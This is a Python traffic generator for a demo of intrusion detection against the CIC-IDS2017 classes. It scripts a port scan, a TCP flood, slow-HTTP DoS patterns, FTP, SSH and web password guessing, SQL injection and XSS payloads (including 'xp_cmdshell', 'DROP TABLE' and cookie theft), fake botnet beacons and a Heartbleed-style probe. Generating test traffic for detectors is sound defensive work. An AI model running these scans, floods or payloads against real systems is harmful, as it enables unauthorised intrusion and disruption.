"""
Network Traffic & Attack Generator for Multi-PC Demonstration
Project: AI Cyber Defense: Intrusion Detection & Autonomous Response

Run this script on Machine B (Attacker / Client Laptop) to send real live network
flows to Machine A (Defender IP running live_sensor.py + predict.py).

Supports ALL 15 CIC-IDS2017 traffic classes:
  benign, portscan, ddos, dos-hulk, dos-goldeneye, dos-slowloris, dos-slowhttptest,
  ftp-patator, ssh-patator, web-bruteforce, sqli, xss, bot, heartbleed, infiltration, all
"""

import time
import socket
import argparse
import urllib.parse
from concurrent.futures import ThreadPoolExecutor


def send_benign_traffic(target: str, count: int = 5):
    """Simulates realistic human web browsing."""
    print(f"\n[+] [BENIGN] Sending normal web browsing traffic to http://{target}:80 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3.0)
            s.connect((target, 80))
            request = f"GET / HTTP/1.1\r\nHost: {target}\r\nUser-Agent: Mozilla/5.0\r\nAccept: text/html\r\nConnection: close\r\n\r\n"
            s.sendall(request.encode())
            resp = s.recv(1024)
            s.close()
            print(f"  [{i+1}/{count}] Normal Web Request completed ({len(resp)} bytes returned).")
            time.sleep(1.2)
        except Exception as e:
            print(f"  [{i+1}/{count}] Connection error: {e}")
            time.sleep(1.0)
    print("[OK] Benign browsing session ended.\n")


def send_portscan(target: str):
    """Simulates rapid network reconnaissance scanning."""
    ports = [21, 22, 23, 25, 53, 80, 110, 443, 3306, 4444, 8080, 8888, 9999]
    print(f"\n[!] [PORTSCAN] Rapidly scanning {len(ports)} ports on {target} ...")
    for p in ports:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.15)
            res = s.connect_ex((target, p))
            s.close()
            print(f"  -> Probed Port {p:5d} : {'OPEN' if res == 0 else 'CLOSED/FILTERED'}")
            time.sleep(0.01)
        except Exception:
            pass
    print("[OK] PortScan sequence completed.\n")


def send_ddos_flood(target: str, rate: int = 50, duration_sec: int = 4):
    """Simulates high-rate TCP volumetric flood attack (DDoS)."""
    print(f"\n[!] [DDOS] Blasting high-frequency TCP flood packets to {target}:80 ...")
    t_end = time.time() + duration_sec
    sent_count = 0

    def single_probe():
        nonlocal sent_count
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.3)
            s.connect((target, 80))
            s.sendall(b"X" * 1024)
            s.close()
            sent_count += 1
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=20) as executor:
        while time.time() < t_end:
            futures = [executor.submit(single_probe) for _ in range(max(1, rate // 5))]
            for f in futures:
                f.result()
            time.sleep(0.05)

    print(f"[OK] DDoS flood ended. Total packets blasted: {sent_count}\n")


def send_dos_hulk(target: str, count: int = 8):
    """Simulates DoS HULK cache-busting randomized HTTP GET flood."""
    print(f"\n[!] [DOS HULK] Sending randomized cache-busting HTTP GET flood to {target}:80 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 80))
            req = f"GET /?hulk={int(time.time()*1000)}_{i} HTTP/1.1\r\nHost: {target}\r\nUser-Agent: HULK-Flood/{i}\r\nConnection: close\r\n\r\n"
            s.sendall(req.encode())
            s.recv(512)
            s.close()
            print(f"  [{i+1}/{count}] Sent DoS HULK request")
            time.sleep(0.1)
        except Exception as e:
            print(f"  [{i+1}/{count}] Error: {e}")
    print("[OK] DoS HULK completed.\n")


def send_dos_goldeneye(target: str, count: int = 6):
    """Simulates DoS GoldenEye Keep-Alive HTTP flood."""
    print(f"\n[!] [DOS GOLDENEYE] Sending Keep-Alive GoldenEye requests to {target}:80 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 80))
            req = f"GET / HTTP/1.1\r\nHost: {target}\r\nUser-Agent: GoldenEye/{i}\r\nConnection: keep-alive\r\n\r\n"
            s.sendall(req.encode())
            s.recv(512)
            s.close()
            print(f"  [{i+1}/{count}] Sent GoldenEye Keep-Alive flow")
            time.sleep(0.15)
        except Exception as e:
            print(f"  [{i+1}/{count}] Error: {e}")
    print("[OK] DoS GoldenEye completed.\n")


def send_dos_slowloris(target: str, count: int = 3):
    """Simulates DoS Slowloris partial HTTP header attack."""
    print(f"\n[!] [DOS SLOWLORIS] Opening slow partial HTTP header connections to {target}:80 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3.0)
            s.connect((target, 80))
            s.sendall(f"GET / HTTP/1.1\r\nHost: {target}\r\n".encode())
            time.sleep(0.6)
            s.sendall(b"X-Slowloris-KeepAlive: 1\r\n")
            time.sleep(0.6)
            s.sendall(b"\r\n")
            s.recv(256)
            s.close()
            print(f"  [{i+1}/{count}] Completed slowloris partial-header flow")
        except Exception as e:
            print(f"  [{i+1}/{count}] Error: {e}")
    print("[OK] DoS Slowloris completed.\n")


def send_dos_slowhttptest(target: str, count: int = 3):
    """Simulates DoS Slowhttptest slow HTTP POST body attack."""
    print(f"\n[!] [DOS SLOWHTTPTEST] Sending slow HTTP POST body to {target}:80 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3.0)
            s.connect((target, 80))
            s.sendall(f"POST /slowhttp HTTP/1.1\r\nHost: {target}\r\nContent-Length: 5000\r\n\r\n".encode())
            time.sleep(0.6)
            s.sendall(b"A=1&")
            time.sleep(0.6)
            s.close()
            print(f"  [{i+1}/{count}] Completed Slowhttptest flow")
        except Exception as e:
            print(f"  [{i+1}/{count}] Error: {e}")
    print("[OK] DoS Slowhttptest completed.\n")


def send_ftp_bruteforce(target: str, attempts: int = 5):
    """Simulates FTP-Patator credential guessing on Port 21."""
    print(f"\n[!] [FTP-PATATOR] Launching FTP brute-force attempts on {target}:21 ...")
    passwords = ["admin", "123456", "ftpuser", "password", "root"]
    for i, pwd in enumerate(passwords[:attempts]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 21))
            s.recv(256)
            s.sendall(f"USER anonymous\r\nPASS {pwd}\r\n".encode())
            s.close()
            print(f"  [Attempt {i+1}/{attempts}] FTP PASS={pwd}")
            time.sleep(0.2)
        except Exception as e:
            print(f"  [Attempt {i+1}] Error: {e}")
    print("[OK] FTP-Patator completed.\n")


def send_ssh_bruteforce(target: str, attempts: int = 8):
    """Simulates automated credential guessing on Port 22 (SSH-Patator)."""
    print(f"\n[!] [SSH-PATATOR] Launching repetitive password attempts on {target}:22 ...")
    fake_passwords = ["admin", "root", "toor", "123456", "password", "administrator", "guest", "ubuntu"]
    for i, pwd in enumerate(fake_passwords[:attempts]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 22))
            s.recv(256)
            s.sendall(f"SSH-2.0-Putty_Release_0.78\r\nAUTH root:{pwd}\r\n".encode())
            s.close()
            print(f"  [Attempt {i+1}/{attempts}] Injected credential payload 'root:{pwd}'")
            time.sleep(0.2)
        except Exception as e:
            print(f"  [Attempt {i+1}] Error: {e}")
    print("[OK] SSH brute-force attack completed.\n")


def send_web_bruteforce(target: str, attempts: int = 5):
    """Simulates Web Attack - Brute Force against HTTP login form."""
    print(f"\n[!] [WEB BRUTE FORCE] Sending credential stuffing POST /login to {target}:80 ...")
    passwords = ["admin123", "qwerty", "letmein", "pass1234", "welcome1"]
    for i, pwd in enumerate(passwords[:attempts]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 80))
            body = f"username=admin&password={pwd}"
            req = f"POST /login HTTP/1.1\r\nHost: {target}\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}"
            s.sendall(req.encode())
            s.recv(512)
            s.close()
            print(f"  [Attempt {i+1}/{attempts}] POST /login password={pwd}")
            time.sleep(0.2)
        except Exception as e:
            print(f"  [Attempt {i+1}] Error: {e}")
    print("[OK] Web Brute Force completed.\n")


def send_sql_injection(target: str, count: int = 4):
    """Simulates SQL injection malicious payloads targeting web applications."""
    print(f"\n[!] [WEB ATTACK SQL INJECTION] Injecting SQLi payloads into {target}:80 ...")
    payloads = [
        "admin' OR '1'='1",
        "' UNION SELECT null, username, password FROM users--",
        "1; DROP TABLE logs--",
        "' OR 1=1; EXEC xp_cmdshell('whoami')--",
    ]
    for i, sqli in enumerate(payloads[:count]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((target, 80))
            encoded_sqli = urllib.parse.quote(sqli)
            request = f"GET /login?user={encoded_sqli} HTTP/1.1\r\nHost: {target}\r\nConnection: close\r\n\r\n"
            s.sendall(request.encode())
            s.recv(512)
            s.close()
            print(f"  [Payload {i+1}] Injected: {sqli}")
            time.sleep(0.4)
        except Exception as e:
            print(f"  [Payload {i+1}] Error: {e}")
    print("[OK] SQL Injection test completed.\n")


def send_xss_attack(target: str, count: int = 3):
    """Simulates Web Attack - XSS payloads targeting web applications."""
    print(f"\n[!] [WEB ATTACK XSS] Injecting XSS payloads into {target}:80 ...")
    payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert(document.cookie)>",
        "javascript:alert(1)",
    ]
    for i, xss in enumerate(payloads[:count]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((target, 80))
            encoded = urllib.parse.quote(xss)
            req = f"GET /search?q={encoded} HTTP/1.1\r\nHost: {target}\r\nConnection: close\r\n\r\n"
            s.sendall(req.encode())
            s.recv(512)
            s.close()
            print(f"  [Payload {i+1}] Injected XSS: {xss}")
            time.sleep(0.4)
        except Exception as e:
            print(f"  [Payload {i+1}] Error: {e}")
    print("[OK] XSS test completed.\n")


def send_bot_beacon(target: str, count: int = 4):
    """Simulates Botnet C2 beacon callbacks on Port 4444."""
    print(f"\n[!] [BOTNET C2] Sending botnet C2 beacons to {target}:4444 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 4444))
            s.sendall(f"BEACON|HOST=WIN-CLIENT|C2_CMD=POLL|SEQ={i}\n".encode())
            s.recv(128)
            s.close()
            print(f"  [Beacon {i+1}/{count}] C2 callback sent")
            time.sleep(0.3)
        except Exception as e:
            print(f"  [Beacon {i+1}] Error: {e}")
    print("[OK] Botnet beacon test completed.\n")


def send_heartbleed(target: str, count: int = 3):
    """Simulates Heartbleed TLS Heartbeat exploit on Port 443 (falls back to 9999)."""
    print(f"\n[!] [HEARTBLEED] Sending malformed TLS Heartbeat probes to {target} ...")
    for i in range(count):
        for port in (443, 9999):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                s.connect((target, port))
                s.sendall(b"\x18\x03\x02\x00\x03\x01\x40\x00HEARTBLEED_PROBE")
                s.recv(256)
                s.close()
                print(f"  [Probe {i+1}/{count}] Sent TLS Heartbeat exploit to port {port}")
                break
            except Exception:
                continue
        time.sleep(0.3)
    print("[OK] Heartbleed test completed.\n")


def send_infiltration(target: str, count: int = 3):
    """Simulates post-exploitation lateral movement / data exfiltration on Port 3306 / 9999."""
    print(f"\n[!] [INFILTRATION] Simulating lateral movement & exfiltration to {target}:3306 ...")
    for i in range(count):
        for port in (3306, 9999):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                s.connect((target, port))
                s.sendall(f"INFILTRATE|EXFIL_DUMP|SELECT * FROM credentials_batch_{i}\n".encode())
                s.recv(256)
                s.close()
                print(f"  [Stage {i+1}/{count}] Lateral exfiltration payload sent to port {port}")
                break
            except Exception:
                continue
        time.sleep(0.3)
    print("[OK] Infiltration test completed.\n")


MODE_DISPATCH = {
    "benign": lambda t, r: send_benign_traffic(t),
    "portscan": lambda t, r: send_portscan(t),
    "ddos": lambda t, r: send_ddos_flood(t, rate=r),
    "dos-hulk": lambda t, r: send_dos_hulk(t),
    "dos-goldeneye": lambda t, r: send_dos_goldeneye(t),
    "dos-slowloris": lambda t, r: send_dos_slowloris(t),
    "dos-slowhttptest": lambda t, r: send_dos_slowhttptest(t),
    "ftp-patator": lambda t, r: send_ftp_bruteforce(t),
    "ssh-patator": lambda t, r: send_ssh_bruteforce(t),
    "web-bruteforce": lambda t, r: send_web_bruteforce(t),
    "sqli": lambda t, r: send_sql_injection(t),
    "xss": lambda t, r: send_xss_attack(t),
    "bot": lambda t, r: send_bot_beacon(t),
    "heartbleed": lambda t, r: send_heartbleed(t),
    "infiltration": lambda t, r: send_infiltration(t),
}


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Multi-PC Live Traffic Generator (All 15 Classes)")
    parser.add_argument("--target", default="127.0.0.1", help="Target IP of Machine A (e.g. 192.168.1.31)")
    parser.add_argument(
        "--mode",
        default="portscan",
        choices=list(MODE_DISPATCH.keys()) + ["all"],
        help="Traffic mode to generate",
    )
    parser.add_argument("--rate", type=int, default=50, help="Packet flood rate for DDoS")
    args = parser.parse_args()

    print("=" * 70)
    print("🚀  AI CYBER DEFENSE: MULTI-PC LIVE TRAFFIC GENERATOR")
    print("=" * 70)
    print(f"Target Defender IP : {args.target}")
    print(f"Selected Mode      : {args.mode.upper()}")
    print("=" * 70)

    if args.mode == "all":
        for m_name, fn in MODE_DISPATCH.items():
            fn(args.target, args.rate)
    else:
        MODE_DISPATCH[args.mode](args.target, args.rate)
